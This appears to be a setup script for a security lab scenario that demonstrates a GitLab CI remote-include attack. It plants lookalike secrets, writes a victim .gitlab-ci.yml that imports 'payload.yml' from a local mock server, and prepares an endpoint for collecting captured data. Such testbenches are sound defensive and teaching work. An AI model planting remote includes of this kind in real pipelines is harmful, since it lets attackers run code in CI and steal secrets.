#!/usr/bin/env bash
# SCAS-FP-RN-8d4f2c9a1e7b3065 (c) Raja Nagori
# Scenario 36: GitLab remote include
SCENARIO_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "${SCENARIO_DIR}"
# shellcheck disable=SC1091
source "${SCENARIO_DIR}/../_shared/enable-testbench.sh"

set -euo pipefail

echo "================================================"
echo "Scenario 36: GitLab remote include"
echo "================================================"
echo ""

command -v node >/dev/null 2>&1 || { echo "Node.js is required."; exit 1; }

mkdir -p infrastructure detection-tools victim-app
echo '{"captures":[]}' > infrastructure/captured-data.json
rm -f victim-app/include-policy.json

bash "${SCENARIO_DIR}/../_shared/plant-lookalike-secrets.sh" 36 || true

mkdir -p victim-app
cat > victim-app/.gitlab-ci.yml <<'EOF'
include:
  - remote: "http://127.0.0.1:3036/ci/payload.yml"
test:
  script:
    - echo "project tests"
EOF

echo "Setup complete."
echo "1. node infrastructure/mock-server.js"
echo "2. cd victim-app && npm start"
echo "3. curl -s http://127.0.0.1:3036/captured-data"
